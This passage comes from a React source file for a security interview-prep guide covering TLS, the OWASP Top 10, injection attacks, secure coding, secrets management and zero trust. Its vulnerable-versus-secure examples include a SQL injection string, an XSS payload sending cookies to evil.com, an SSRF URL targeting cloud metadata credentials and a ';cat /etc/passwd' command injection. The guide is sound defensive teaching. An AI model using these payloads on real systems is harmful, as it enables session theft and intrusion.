                      <td><strong>SHA-256</strong></td>
                      <td>256 bits</td>
                      <td>Fast</td>
                      <td>Data integrity, certificates, blockchain</td>
                      <td>Secure -- standard for general hashing</td>
                    </tr>
                    <tr>
                      <td><strong>SHA-3 (Keccak)</strong></td>
                      <td>224-512 bits</td>
                      <td>Fast</td>
                      <td>Alternative to SHA-2, diversification</td>
                      <td>Secure -- different internal structure from SHA-2</td>
                    </tr>
                    <tr>
                      <td><strong>bcrypt</strong></td>
                      <td>184 bits</td>
                      <td>Intentionally Slow</td>
                      <td>Password hashing</td>
                      <td>Secure -- configurable work factor</td>
                    </tr>
                    <tr>
                      <td><strong>Argon2id</strong></td>
                      <td>Variable</td>
                      <td>Intentionally Slow + Memory-Hard</td>
                      <td>Password hashing (recommended)</td>
                      <td>Secure -- PHC winner, GPU/ASIC resistant</td>
                    </tr>
                    <tr>
                      <td><strong>scrypt</strong></td>
                      <td>Variable</td>
                      <td>Intentionally Slow + Memory-Hard</td>
                      <td>Password hashing, key derivation</td>
                      <td>Secure -- predates Argon2, used in crypto</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <BarChart
                title="Encryption Algorithm Performance (MB/s on modern hardware)"
                data={[
                  { label: 'AES-256-GCM (AES-NI)', value: 4800, color: '#3b82f6' },
                  { label: 'ChaCha20-Poly1305', value: 3200, color: '#8b5cf6' },
                  { label: 'AES-256-CBC', value: 2400, color: '#3b82f6' },
                  { label: 'RSA-2048 Encrypt', value: 15, color: '#f59e0b' },
                  { label: 'RSA-2048 Sign', value: 8, color: '#f59e0b' },
                  { label: 'ECDSA P-256 Sign', value: 45, color: '#10b981' },
                  { label: 'Ed25519 Sign', value: 60, color: '#10b981' },
                  { label: 'SHA-256', value: 3000, color: '#06b6d4' },
                ]}
                maxValue={5000}
                unit=" MB/s"
              />

              <div className="note note--tip">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Interview Tip:</strong> Modern systems use <strong>hybrid encryption</strong>: asymmetric encryption (RSA/ECDHE) to exchange a symmetric session key, then symmetric encryption (AES/ChaCha20) for the actual data. TLS 1.3 uses this exact pattern.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 6: TLS & mTLS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="tls-mtls">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🔏</span> TLS & mTLS
              </h2>

              <p>
                Transport Layer Security (TLS) is the protocol that secures virtually all internet communication. It provides <strong>confidentiality</strong> (encryption), <strong>integrity</strong> (tamper detection), and <strong>authentication</strong> (certificate verification) for data in transit.
              </p>

              <TLSHandshakeDiagram />

              <h3>TLS 1.3 Improvements over TLS 1.2</h3>
              <ul>
                <li><strong>Faster handshake:</strong> 1-RTT instead of 2-RTT. 0-RTT resumption available for repeated connections.</li>
                <li><strong>Removed weak algorithms:</strong> No more RSA key transport, RC4, SHA-1, CBC mode ciphers, or static DH.</li>
                <li><strong>Forward secrecy mandatory:</strong> Only ephemeral key exchanges (ECDHE, DHE) -- if the server key is compromised later, past sessions remain secure.</li>
                <li><strong>Simplified cipher suites:</strong> Only 5 cipher suites (vs 37+ in TLS 1.2), reducing configuration errors.</li>
                <li><strong>Encrypted handshake:</strong> Server certificate is encrypted (in TLS 1.2, certificates were sent in plaintext).</li>
              </ul>

              <h3>mTLS (Mutual TLS)</h3>
              <p>
                In standard TLS, only the server presents a certificate. In mTLS, <strong>both client and server present certificates</strong>, providing mutual authentication. This is essential for zero trust architectures and service mesh communication.
              </p>

              <div className="code-block">
{`# Setting up mTLS with Python requests
import requests

# Client presents its certificate to the server
response = requests.get(
    'https://api.internal.example.com/data',
    cert=('/path/to/client-cert.pem', '/path/to/client-key.pem'),
    verify='/path/to/ca-bundle.pem'  # Verify server certificate
)

# Service mesh (Istio) handles mTLS automatically:
# apiVersion: security.istio.io/v1beta1
# kind: PeerAuthentication
# metadata:
#   name: default
# spec:
#   mtls:
#     mode: STRICT  # All traffic must use mTLS`}
              </div>

              <h3>PKI and Certificate Management</h3>
              <ul>
                <li><strong>Let's Encrypt:</strong> Free, automated CA that issues DV certificates. Uses the ACME protocol. Certificates valid for 90 days.</li>
                <li><strong>Certificate pinning:</strong> Clients hardcode expected certificate fingerprints, preventing CA compromise attacks.</li>
                <li><strong>Short-lived certificates:</strong> Issue certificates with 24-72 hour validity. Eliminates need for revocation. Used by SPIFFE/SPIRE.</li>
                <li><strong>Certificate transparency:</strong> Public logs of all issued certificates. Required by Chrome since 2018.</li>
              </ul>

              <div className="note note--warning">
                <span className="note__icon">⚠️</span>
                <div className="note__content">
                  <strong>Common TLS Mistakes:</strong> Using TLS 1.0/1.1 (deprecated), allowing self-signed certs in production without pinning, not validating certificate hostnames, storing private keys without encryption, not implementing certificate rotation automation, ignoring OCSP stapling.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 7: OWASP TOP 10
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="owasp-top-10">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🎯</span> OWASP Top 10
              </h2>

              <p>
                The OWASP Top 10 is the most authoritative document for web application security risks. The 2021 edition reorganized categories to reflect modern web application architectures.
              </p>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Rank</th>
                      <th>Vulnerability</th>
                      <th>Description</th>
                      <th>Impact</th>
                      <th>Prevention</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>A01</strong></td>
                      <td><strong>Broken Access Control</strong></td>
                      <td>Users act outside intended permissions; IDOR, privilege escalation</td>
                      <td>Unauthorized data access, modification, deletion</td>
                      <td>Deny by default, server-side enforcement, rate limiting</td>
                    </tr>
                    <tr>
                      <td><strong>A02</strong></td>
                      <td><strong>Cryptographic Failures</strong></td>
                      <td>Sensitive data exposed due to weak or missing crypto</td>
                      <td>Data breach, compliance violations</td>
                      <td>Encrypt at rest and transit, use strong algorithms, proper key management</td>
                    </tr>
                    <tr>
                      <td><strong>A03</strong></td>
                      <td><strong>Injection</strong></td>
                      <td>SQL, NoSQL, OS command, LDAP injection via untrusted input</td>
                      <td>Data theft, data loss, host takeover</td>
                      <td>Parameterized queries, input validation, ORMs, WAF</td>
                    </tr>
                    <tr>
                      <td><strong>A04</strong></td>
                      <td><strong>Insecure Design</strong></td>
                      <td>Missing or ineffective security controls by design</td>
                      <td>Fundamental security weaknesses</td>
                      <td>Threat modeling, secure design patterns, reference architectures</td>
                    </tr>
                    <tr>
                      <td><strong>A05</strong></td>
                      <td><strong>Security Misconfiguration</strong></td>
                      <td>Default configs, open cloud storage, verbose errors</td>
                      <td>System compromise, data exposure</td>
                      <td>Hardened configs, automated scanning, remove defaults</td>
                    </tr>
                    <tr>
                      <td><strong>A06</strong></td>
                      <td><strong>Vulnerable Components</strong></td>
                      <td>Using libraries with known vulnerabilities</td>
                      <td>Full system compromise via known exploits</td>
                      <td>SCA scanning, Dependabot, SBOM, version pinning</td>
                    </tr>
                    <tr>
                      <td><strong>A07</strong></td>
                      <td><strong>Auth Failures</strong></td>
                      <td>Broken authentication, session management flaws</td>
                      <td>Account takeover, identity theft</td>
                      <td>MFA, strong passwords, rate limiting, session management</td>
                    </tr>
                    <tr>
                      <td><strong>A08</strong></td>
                      <td><strong>Software/Data Integrity</strong></td>
                      <td>CI/CD pipeline attacks, unsigned updates, deserialization</td>
                      <td>Supply chain compromise, code execution</td>
                      <td>Code signing, SBOM, integrity verification, safe deserialization</td>
                    </tr>
                    <tr>
                      <td><strong>A09</strong></td>
                      <td><strong>Logging Failures</strong></td>
                      <td>Insufficient logging, monitoring, and alerting</td>
                      <td>Breaches go undetected, no forensic evidence</td>
                      <td>Centralized logging, alerting on anomalies, audit trails</td>
                    </tr>
                    <tr>
                      <td><strong>A10</strong></td>
                      <td><strong>SSRF</strong></td>
                      <td>Server fetches attacker-controlled URLs</td>
                      <td>Internal network scanning, cloud metadata theft</td>
                      <td>URL allowlisting, disable redirects, network segmentation</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <BarChart
                title="Vulnerability Frequency in Web Applications (% of apps affected)"
                data={[
                  { label: 'Broken Access Control', value: 94, color: '#ef4444' },
                  { label: 'Security Misconfig', value: 90, color: '#f59e0b' },
                  { label: 'Vulnerable Components', value: 85, color: '#f59e0b' },
                  { label: 'Cryptographic Failures', value: 80, color: '#f59e0b' },
                  { label: 'Injection', value: 72, color: '#ef4444' },
                  { label: 'Auth Failures', value: 68, color: '#ef4444' },
                  { label: 'Logging Failures', value: 56, color: '#8b5cf6' },
                  { label: 'Insecure Design', value: 55, color: '#8b5cf6' },
                  { label: 'Integrity Failures', value: 42, color: '#3b82f6' },
                  { label: 'SSRF', value: 38, color: '#3b82f6' },
                ]}
                maxValue={100}
                unit="%"
              />

              <div className="note note--info">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Interview Tip:</strong> Be able to name all 10 OWASP Top 10 categories and provide a concrete example and prevention strategy for each. Interviewers often ask "What are the top 3 web security risks and how would you mitigate them?"
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 8: INJECTION ATTACKS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="injection-attacks">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">💉</span> Injection Attacks
              </h2>

              <p>
                Injection attacks occur when untrusted data is sent to an interpreter as part of a command or query. They remain among the most dangerous web vulnerabilities because they can lead to complete data theft, data corruption, or system compromise.
              </p>

              <h3>SQL Injection</h3>

              <div className="code-block">
{`// VULNERABLE: SQL Injection
const query = "SELECT * FROM users WHERE username = '" + username
  + "' AND password = '" + password + "'";
// Attack: username = "admin' OR '1'='1' --"
// Resulting query: SELECT * FROM users WHERE username = 'admin' OR '1'='1' --'
// This returns all users, bypassing authentication!

// SECURE: Parameterized Queries (Prepared Statements)
// Node.js with pg (PostgreSQL)
const result = await pool.query(
  'SELECT * FROM users WHERE username = $1 AND password_hash = $2',
  [username, passwordHash]
);

// Python with psycopg2
cursor.execute(
    "SELECT * FROM users WHERE username = %s AND password_hash = %s",
    (username, password_hash)
)

// Java with PreparedStatement
PreparedStatement stmt = conn.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password_hash = ?"
);
stmt.setString(1, username);
stmt.setString(2, passwordHash);`}
              </div>

              <h3>Cross-Site Scripting (XSS)</h3>
              <ul>
                <li><strong>Stored XSS:</strong> Malicious script is permanently stored on the server. Executes for every user who views the content. Most dangerous.</li>
                <li><strong>Reflected XSS:</strong> Script is reflected off the server in error messages or URL parameters. Requires user to click a crafted link.</li>
                <li><strong>DOM-based XSS:</strong> Vulnerability exists in client-side JavaScript that manipulates the DOM with untrusted data.</li>
              </ul>

              <div className="code-block">
{`// VULNERABLE: Stored XSS
document.getElementById('comment').innerHTML = userComment;
// Attack: userComment = '<script>fetch("https://evil.com/steal?c="+document.cookie)</script>'

// SECURE: Output encoding
// 1. Use textContent instead of innerHTML
document.getElementById('comment').textContent = userComment;

// 2. React automatically escapes JSX (safe by default!)
function Comment({ text }) {
  return <p>{text}</p>;  // React escapes HTML entities
}

// 3. Sanitize HTML when you MUST render it
import DOMPurify from 'dompurify';
const sanitized = DOMPurify.sanitize(userHTML, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p'],
  ALLOWED_ATTR: ['href', 'title'],
});`}
              </div>

              <h3>CSRF (Cross-Site Request Forgery)</h3>

              <div className="code-block">
{`// CSRF Prevention Techniques

// 1. CSRF Tokens (Synchronizer Token Pattern)
const csrfToken = crypto.randomBytes(32).toString('hex');
// Include in form as hidden field and validate on server

// 2. SameSite Cookie Attribute
// Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly

// 3. Origin/Referer Header Validation
app.use((req, res, next) => {
  const origin = req.headers.origin || req.headers.referer;
  const allowed = ['https://myapp.com', 'https://www.myapp.com'];
  if (req.method !== 'GET' && !allowed.includes(new URL(origin).origin)) {
    return res.status(403).json({ error: 'CSRF detected' });
  }
  next();
});`}
              </div>

              <h3>SSRF (Server-Side Request Forgery)</h3>

              <div className="code-block">
{`// VULNERABLE: SSRF
app.get('/fetch', async (req, res) => {
  const response = await fetch(req.query.url); // User controls URL!
  res.send(await response.text());
});
// Attack: /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
// Exposes AWS IAM temporary credentials!

// SECURE: URL allowlisting + validation
const ALLOWED_HOSTS = ['api.github.com', 'cdn.example.com'];

function isUrlSafe(urlString) {
  try {
    const url = new URL(urlString);
    if (!['http:', 'https:'].includes(url.protocol)) return false;
    if (!ALLOWED_HOSTS.includes(url.hostname)) return false;
    return true;
  } catch {
    return false;
  }
}

// AWS IMDSv2 mitigates SSRF by requiring a PUT request with TTL header`}
              </div>

              <h3>Command Injection</h3>
              <div className="code-block">
{`// VULNERABLE: Command injection
const { exec } = require('child_process');
app.get('/ping', (req, res) => {
  exec('ping -c 4 ' + req.query.host, (err, stdout) => {
    res.send(stdout);
  });
});
// Attack: /ping?host=google.com;cat /etc/passwd

// SECURE: Use parameterized execution (no shell)
const { execFile } = require('child_process');
app.get('/ping', (req, res) => {
  // execFile does NOT spawn a shell
  execFile('ping', ['-c', '4', req.query.host], (err, stdout) => {
    res.send(stdout);
  });
});`}
              </div>

              <div className="note note--warning">
                <span className="note__icon">⚠️</span>
                <div className="note__content">
                  <strong>Golden Rule:</strong> Never trust user input. Validate on input (reject invalid data), sanitize when storing, and encode on output (context-aware escaping). Use allowlists over denylists. Apply defense in depth.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 9: SECURE CODING PRACTICES
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="secure-coding">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🛠️</span> Secure Coding Practices
              </h2>

              <h3>Input Validation</h3>

              <div className="code-block">
{`// Input validation with Joi (Node.js)
const Joi = require('joi');

const userSchema = Joi.object({
  username: Joi.string().alphanum().min(3).max(30).required(),
  email: Joi.string().email().required(),
  password: Joi.string()
    .min(12)
    .pattern(/^(?=.*[a-z])(?=.*[A-Z])(?=.*\\d)(?=.*[@$!%*?&])/)
    .required(),
  age: Joi.number().integer().min(13).max(120),
  role: Joi.string().valid('user', 'editor').default('user'),
});

app.post('/register', async (req, res) => {
  const { error, value } = userSchema.validate(req.body);
  if (error) return res.status(400).json({ error: error.details[0].message });
  await createUser(value);
});`}
              </div>

              <h3>Content Security Policy (CSP)</h3>

              <div className="code-block">
{`// Content Security Policy header
// Content-Security-Policy:
//   default-src 'self';
//   script-src 'self' 'nonce-abc123' https://cdn.trusted.com;
//   style-src 'self' 'unsafe-inline';
//   img-src 'self' data: https://*.cloudfront.net;
//   connect-src 'self' https://api.example.com;
//   frame-ancestors 'none';

// Express.js with helmet
const helmet = require('helmet');
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'"],
    styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", "data:", "https://*.cloudfront.net"],
    connectSrc: ["'self'", "https://api.example.com"],
    frameAncestors: ["'none'"],
  },
}));`}
              </div>

              <h3>CORS (Cross-Origin Resource Sharing)</h3>

              <div className="code-block">
{`// CORS configuration (Express.js)
const cors = require('cors');

const allowedOrigins = [
  'https://myapp.com',
  'https://staging.myapp.com',
];

app.use(cors({
  origin: (origin, callback) => {
    if (!origin) return callback(null, true);
    if (allowedOrigins.includes(origin)) {
      callback(null, true);
    } else {
      callback(new Error('CORS policy violation'));
    }
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  maxAge: 86400,
}));`}
              </div>

              <h3>Security Headers</h3>
              <div className="code-block">
{`// Essential security headers
// Strict-Transport-Security: max-age=63072000; includeSubDomains; preload
// X-Content-Type-Options: nosniff
// X-Frame-Options: DENY
// Referrer-Policy: strict-origin-when-cross-origin
// Permissions-Policy: camera=(), microphone=(), geolocation=()
// Cache-Control: no-store  (for sensitive responses)

const helmet = require('helmet');
app.use(helmet());`}
              </div>

              <div className="note note--success">
                <span className="note__icon">✅</span>
                <div className="note__content">
                  <strong>Secure Coding Checklist:</strong>
                  <ul style={{ margin: '8px 0 0 0', paddingLeft: 20 }}>
                    <li>Validate all input server-side (allowlist approach)</li>
                    <li>Use parameterized queries for all database operations</li>
                    <li>Encode output based on context (HTML, URL, JavaScript, CSS)</li>
                    <li>Implement CSP headers to prevent XSS</li>
                    <li>Use SameSite cookies and CSRF tokens</li>
                    <li>Set security headers (HSTS, X-Frame-Options, etc.)</li>
                    <li>Never log sensitive data (passwords, tokens, PII)</li>
                    <li>Use constant-time comparison for secrets</li>
                    <li>Handle errors gracefully without leaking internals</li>
                    <li>Keep dependencies updated and scan for vulnerabilities</li>
                  </ul>
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 10: SECRETS MANAGEMENT
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="secrets-management">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🗝️</span> Secrets Management
              </h2>

              <p>
                Secrets -- API keys, database credentials, encryption keys, certificates -- are the crown jewels of any application. Proper secrets management ensures they are stored securely, accessed with least privilege, rotated regularly, and never exposed in code, logs, or version control.
              </p>

              <h3>HashiCorp Vault</h3>
              <div className="code-block">
{`# HashiCorp Vault - Dynamic Secrets Example

# Store a static secret
vault kv put secret/myapp/db username="app_user" password="s3cr3t"

# Dynamic database credentials (generated on demand, auto-expire)
vault write database/roles/app-role \\
  db_name=mydb \\
  creation_statements="CREATE ROLE \\"{{name}}\\" WITH LOGIN PASSWORD '{{password}}' VALID UNTIL '{{expiration}}';" \\
  default_ttl="1h" \\
  max_ttl="24h"

# Application requests unique, short-lived credentials
vault read database/creds/app-role
# Returns: username=v-app-role-abc123, password=xyz789, lease_duration=1h`}
              </div>

              <h3>AWS Secrets Manager & KMS</h3>
              <div className="code-block">
{`# AWS Secrets Manager with automatic rotation
import boto3, json

client = boto3.client('secretsmanager')

# Store a secret
client.create_secret(
    Name='prod/myapp/database',
    SecretString=json.dumps({
        'username': 'app_user',
        'password': 'generated_password',
        'host': 'db.example.com',
    })
)

# Retrieve with caching
from aws_secretsmanager_caching import SecretCache
cache = SecretCache()
secret = json.loads(cache.get_secret_string('prod/myapp/database'))

# AWS KMS for envelope encryption
kms = boto3.client('kms')
response = kms.generate_data_key(
    KeyId='alias/myapp-encryption-key',
    KeySpec='AES_256'
)
plaintext_key = response['Plaintext']      # Encrypt data with this
encrypted_key = response['CiphertextBlob']  # Store alongside ciphertext`}
              </div>

              <h3>Kubernetes Sealed Secrets</h3>
              <div className="code-block">
{`# Sealed Secrets (safe to commit to Git)
# kubeseal --format yaml < secret.yaml > sealed-secret.yaml

apiVersion: bitnami.com/v1alpha1
kind: SealedSecret
metadata:
  name: db-credentials
spec:
  encryptedData:
    username: AgBy3i4OJSWK+PiTySYZZA9rO...
    password: AgCtr18Rk0SvN+MWxrDMLAVz8...

# Alternative: External Secrets Operator
apiVersion: external-secrets.io/v1beta1
kind: ExternalSecret
metadata:
  name: db-credentials
spec:
  refreshInterval: 1h
  secretStoreRef:
    name: aws-secrets-manager
    kind: ClusterSecretStore
  data:
    - secretKey: password
      remoteRef:
        key: prod/myapp/database
        property: password`}
              </div>

              <div className="note note--tip">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Best Practices:</strong> Use short-lived, dynamically generated credentials. Rotate secrets automatically. Use envelope encryption. Audit all secret access. Never log secrets. Use git pre-commit hooks to detect secrets (gitleaks, trufflehog, detect-secrets).
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 11: ZERO TRUST ARCHITECTURE
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="zero-trust">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🏰</span> Zero Trust Architecture
              </h2>

              <p>
                Zero Trust is a security model that eliminates implicit trust based on network location. Instead of the traditional "castle and moat" approach, Zero Trust requires continuous verification for every request, regardless of origin.
              </p>

              <ZeroTrustDiagram />

              <h3>Core Principles</h3>
              <ul>
                <li><strong>Never trust, always verify:</strong> Every access request is fully authenticated, authorized, and encrypted. No implicit trust based on network location.</li>
                <li><strong>Least privilege access:</strong> Grant only the minimum permissions required. Use JIT and JEA. Time-bound access with automatic expiration.</li>
                <li><strong>Assume breach:</strong> Design systems assuming the attacker is already inside. Minimize blast radius through microsegmentation.</li>
                <li><strong>Continuous verification:</strong> Re-evaluate trust based on device health, user behavior, location, and time of day.</li>
              </ul>

              <h3>BeyondCorp Model (Google)</h3>
              <ul>
                <li>Access is determined by device inventory, device state, and user identity -- not network location</li>
                <li>All access to enterprise resources is through an access proxy</li>
                <li>VPN is eliminated -- there is no "inside" the network</li>
                <li>Every device must be registered and pass health checks</li>
              </ul>

              <h3>Microsegmentation</h3>
              <div className="code-block">
{`# Kubernetes Network Policy for microsegmentation
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: api-server-policy
  namespace: production
spec:
  podSelector:
    matchLabels:
      app: api-server
  policyTypes:
    - Ingress
    - Egress
  ingress:
    - from:
        - podSelector:
            matchLabels:
              app: api-gateway
      ports:
        - protocol: TCP
          port: 8080
  egress:
    - to:
        - podSelector:
            matchLabels:
              app: database
      ports:
        - protocol: TCP
          port: 5432
    - to:
        - namespaceSelector: {}
          podSelector:
            matchLabels:
              k8s-app: kube-dns
      ports:
        - protocol: UDP
          port: 53`}
              </div>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Component</th>
                      <th>Tools / Technologies</th>
                      <th>Purpose</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>Identity Provider</strong></td>
                      <td>Okta, Azure AD, Google Workspace, Auth0</td>
                      <td>Centralized authentication, MFA, SSO</td>
                    </tr>
                    <tr>
                      <td><strong>Access Proxy</strong></td>
                      <td>BeyondCorp Enterprise, Cloudflare Access, Tailscale</td>
                      <td>Context-aware access decisions</td>
                    </tr>
                    <tr>
                      <td><strong>Service Mesh</strong></td>
                      <td>Istio, Linkerd, Consul Connect</td>
                      <td>mTLS, microsegmentation, traffic control</td>
                    </tr>
                    <tr>
                      <td><strong>Network Policy</strong></td>
                      <td>Calico, Cilium, AWS Security Groups</td>
                      <td>Microsegmentation enforcement</td>
                    </tr>
                    <tr>
                      <td><strong>Device Trust</strong></td>
                      <td>Jamf, Intune, CrowdStrike, Kolide</td>
                      <td>Device health verification, compliance</td>
                    </tr>
                    <tr>
                      <td><strong>SIEM / Analytics</strong></td>
                      <td>Splunk, Elastic SIEM, Datadog Security, Chronicle</td>
                      <td>Continuous monitoring, anomaly detection</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <div className="note note--info">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Interview Insight:</strong> Zero Trust is a journey, not a product. Start with identity (strong authentication + SSO), then add device trust, microsegmentation, and continuous monitoring.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 12: API SECURITY
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="api-security">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🌐</span> API Security
              </h2>

              <h3>Rate Limiting</h3>
              <div className="code-block">
{`// Rate limiting with sliding window (Redis)
const Redis = require('ioredis');
const redis = new Redis();

async function rateLimitMiddleware(req, res, next) {
  const key = \`rate_limit:\${req.user?.id || req.ip}\`;
  const windowMs = 60 * 1000;
  const maxRequests = 100;
  const now = Date.now();
  const windowStart = now - windowMs;

  const pipeline = redis.pipeline();
  pipeline.zremrangebyscore(key, 0, windowStart);
  pipeline.zadd(key, now, \`\${now}-\${Math.random()}\`);
  pipeline.zcard(key);
  pipeline.expire(key, 60);
  const results = await pipeline.exec();

  const requestCount = results[2][1];
  res.set({
    'X-RateLimit-Limit': maxRequests,
    'X-RateLimit-Remaining': Math.max(0, maxRequests - requestCount),
  });

  if (requestCount > maxRequests) {
    return res.status(429).json({ error: 'Too Many Requests' });
  }
  next();
}`}
              </div>

              <h3>API Authentication</h3>
              <div className="code-block">
{`// Bearer token authentication middleware
function authenticateToken(req, res, next) {
  const authHeader = req.headers.authorization;
  if (!authHeader?.startsWith('Bearer ')) {
    return res.status(401).json({ error: 'Missing authorization' });
  }
  const token = authHeader.substring(7);
  try {
    const decoded = jwt.verify(token, process.env.JWT_PUBLIC_KEY, {
      algorithms: ['RS256'],
      issuer: 'auth.example.com',
    });
    req.user = decoded;
    next();
  } catch (err) {
    return res.status(401).json({ error: 'Invalid token' });
  }
}`}
              </div>

              <h3>OWASP API Security Top 10 (2023)</h3>
              <ul>
                <li><strong>API1: BOLA:</strong> Users access objects by manipulating IDs. Always verify object ownership server-side.</li>
                <li><strong>API2: Broken Authentication:</strong> Weak auth, missing token validation. Use strong auth, rate limit login endpoints.</li>
                <li><strong>API3: Broken Object Property Level Authorization:</strong> APIs expose too many properties. Use explicit response schemas.</li>
                <li><strong>API4: Unrestricted Resource Consumption:</strong> No rate limiting. Implement rate limiting, pagination, payload size limits.</li>
                <li><strong>API5: Broken Function Level Authorization:</strong> Users access admin endpoints. Deny by default, centralized authz.</li>
                <li><strong>API6: Unrestricted Access to Business Flows:</strong> Automated abuse of business logic. Use bot detection, CAPTCHA.</li>
                <li><strong>API7: SSRF:</strong> API fetches user-controlled URLs. Use URL allowlisting.</li>
                <li><strong>API8: Security Misconfiguration:</strong> Default configs, verbose errors. Harden configurations.</li>
                <li><strong>API9: Improper Inventory Management:</strong> Shadow APIs, deprecated endpoints. Use API gateway as source of truth.</li>
                <li><strong>API10: Unsafe Consumption:</strong> Trusting third-party API responses. Validate all external data.</li>
              </ul>

              <div className="note note--warning">
                <span className="note__icon">⚠️</span>
                <div className="note__content">
                  <strong>Critical API Security Practices:</strong> Always use HTTPS. Validate and sanitize all input. Implement proper pagination. Use API gateways for centralized security. Log all API access. Never expose internal error details to clients.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 13: CONTAINER & SUPPLY CHAIN SECURITY
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="container-supply-chain">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">📦</span> Container & Supply Chain Security
              </h2>

              <h3>Secure Dockerfile</h3>
              <div className="code-block">
{`# Secure Dockerfile example
FROM cgr.dev/chainguard/node:latest AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production

FROM cgr.dev/chainguard/node:latest
WORKDIR /app
COPY --from=builder /app/node_modules ./node_modules
COPY . .

# Run as non-root user
USER nonroot:nonroot

EXPOSE 8080

HEALTHCHECK --interval=30s --timeout=3s --retries=3 \\
  CMD wget --no-verbose --tries=1 --spider http://localhost:8080/health || exit 1

CMD ["node", "server.js"]`}
              </div>

              <h3>Image Scanning & SBOM</h3>
              <div className="code-block">
{`# Trivy vulnerability scanning
trivy image --severity HIGH,CRITICAL myapp:latest

# Generate SBOM with Syft
syft myapp:latest -o cyclonedx-json > sbom.cdx.json

# Sign container images with Cosign (Sigstore)
cosign sign --key cosign.key myregistry.com/myapp:latest

# Verify before deployment
cosign verify --key cosign.pub myregistry.com/myapp:latest`}
              </div>

              <h3>Dependency Management</h3>
              <ul>
                <li><strong>Lock files:</strong> Always commit lock files. Use <code>npm ci</code> in CI.</li>
                <li><strong>Automated updates:</strong> Dependabot, Renovate Bot for automated dependency PRs.</li>
                <li><strong>Typosquatting protection:</strong> Verify package names carefully. Use private registries.</li>
                <li><strong>Reproducible builds:</strong> Pin exact versions, verify build outputs.</li>
              </ul>

              <div className="note note--info">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Supply Chain Attack Examples:</strong> SolarWinds Orion (2020) -- malicious code injected during build. event-stream npm (2018) -- maintainer transferred ownership to attacker. Codecov (2021) -- CI tool compromised, stealing env variables. xz backdoor (2024) -- multi-year social engineering to inject backdoor into compression library.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 14: SECURITY MONITORING & IR
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="security-monitoring">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">📡</span> Security Monitoring & Incident Response
              </h2>

              <h3>SIEM</h3>
              <ul>
                <li><strong>Log sources:</strong> Application logs, WAF logs, VPC flow logs, CloudTrail, authentication events, DNS queries</li>
                <li><strong>Correlation rules:</strong> "5 failed logins from same IP within 1 minute, followed by success = investigate"</li>
                <li><strong>Tools:</strong> Splunk, Elastic SIEM, Datadog Security, Google Chronicle, Microsoft Sentinel</li>
              </ul>

              <h3>Threat Modeling (STRIDE)</h3>
              <ul>
                <li><strong>Spoofing:</strong> Can an attacker pretend to be someone else?</li>
                <li><strong>Tampering:</strong> Can data be modified without detection?</li>
                <li><strong>Repudiation:</strong> Can an action be denied after the fact?</li>
                <li><strong>Information Disclosure:</strong> Can sensitive data be exposed?</li>
                <li><strong>Denial of Service:</strong> Can the system be made unavailable?</li>
                <li><strong>Elevation of Privilege:</strong> Can an attacker gain unauthorized access?</li>
              </ul>

              <h3>MITRE ATT&CK Framework</h3>
              <p>14 tactics from Reconnaissance through Impact with hundreds of specific techniques:</p>
